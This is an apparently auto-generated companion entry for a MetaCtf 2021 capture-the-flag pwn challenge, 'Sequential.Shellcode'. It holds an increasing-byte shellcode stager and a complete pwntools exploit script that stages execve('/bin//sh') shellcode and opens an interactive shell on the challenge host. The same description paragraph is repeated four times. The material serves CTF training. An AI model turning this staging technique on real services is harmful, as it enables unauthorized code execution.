# Sequential.Shellcode

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F808AD6150CF77B1`
> Repository: nobodyisnobody/write-ups
> Original path: MetaCtf.2021/pwn/Sequential.Shellcode/README.md
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/MetaCtf.2021/pwn/Sequential.Shellcode/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** MetaCtf.2021
**Difficulty:** 

## Description

was a shellcoding pwn challenge from MetaCtf 2021. A very interesting one, got first blood on it, and there was only one solve.. So the concept was to write a shellcode where every byte must be bigger then the preceding one.. a increasing only shellcode..more or less... The shellcode is copied to a memory zone RWX mapped at address 0x0000133713370000 first we use the fact that in the register rcx, you will get the length of shellcode less 1. so we send a shellcode of length 0x10 to have 0x0f in rcx.. that will be usefull for us... let's see registers state when we enter the shellcode: you can see that we set rcx to 0x0f above, and that rdx & rax registers points to the beginning of our shell

## Concept

was a shellcoding pwn challenge from MetaCtf 2021. A very interesting one, got first blood on it, and there was only one solve.. So the concept was to write a shellcode where every byte must be bigger then the preceding one.. a increasing only shellcode..more or less... The shellcode is copied to a memory zone RWX mapped at address 0x0000133713370000 first we use the fact that in the register rcx, you will get the length of shellcode less 1. so we send a shellcode of length 0x10 to have 0x0f in rcx.. that will be usefull for us... let's see registers state when we enter the shellcode: you can see that we set rcx to 0x0f above, and that rdx & rax registers points to the beginning of our shell

## Objective

Reproduce the documented solution for Sequential.Shellcode and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Sequential Shellcode
- Sequential Shellcode (command 2)

## Tools

python, pwntools

## Phases

### exploitation: Sequential Shellcode

was a shellcoding pwn challenge from MetaCtf 2021. A very interesting one, got first blood on it, and there was only one solve.. So the concept was to write a shellcode where every byte must be bigger then the preceding one.. a increasing only shellcode..more or less... The shellcode is copied to a memory zone RWX mapped at address 0x0000133713370000 first we use the fact that in the register rcx, you will get the length of shellcode less 1. so we send a shellcode of length 0x10 to have 0x0f in

```asm
begin:
  add al,5
  or byte ptr[rdx],cl
  and al,0x28
  push rax
  push rcx
  push rbx
  pop rax
  pop rdx
  pop rsi
  jno begin
  .byte 0xf5,0xf6
```

### exploitation: Sequential Shellcode (command 2)

was a shellcoding pwn challenge from MetaCtf 2021. A very interesting one, got first blood on it, and there was only one solve.. So the concept was to write a shellcode where every byte must be bigger then the preceding one.. a increasing only shellcode..more or less... The shellcode is copied to a memory zone RWX mapped at address 0x0000133713370000 first we use the fact that in the register rcx, you will get the length of shellcode less 1. so we send a shellcode of length 0x10 to have 0x0f in

```python3
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF('./sequential')

host, port = "host.cg21.metaproblems.com", "3340"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process(exe.path)

shellc = asm('''
begin:
  add al,5
  or byte ptr[rdx],cl
  and al,0x28
  push rax
  push rcx
  push rbx
  pop rax
  pop rdx
  pop rsi
  jno begin
  .byte 0xf5,0xf6

''')

print(hexdump(shellc))

payload = shellc
p.sendlineafter('bytes?\n', str(len(payload)))

for i in payload:
  p.sendlineafter('> ', str(ord(i)))

shellc2 = asm('''
  .byte 0xf,0x05
  xor eax,eax
  push 0x40
  pop rdx
  syscall
''')

p.send(shellc2.ljust(15,'\x90'))

shellc3 = asm('''
  .byte 0x90,0x90,0x90,0x90,0x90,0x90, 0x90,0x90,0x90
  xor esi, esi
  push rsi
  mov rbx, 0x68732f2f6e69622f
  push rbx
  push rsp
  pop rdi
  imul esi
  mov al, 0x3b
  syscall
''')

p.send(shellc3)

p.interactive()
```

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `MetaCtf.2021/pwn/Sequential.Shellcode/README.md`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/MetaCtf.2021/pwn/Sequential.Shellcode/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
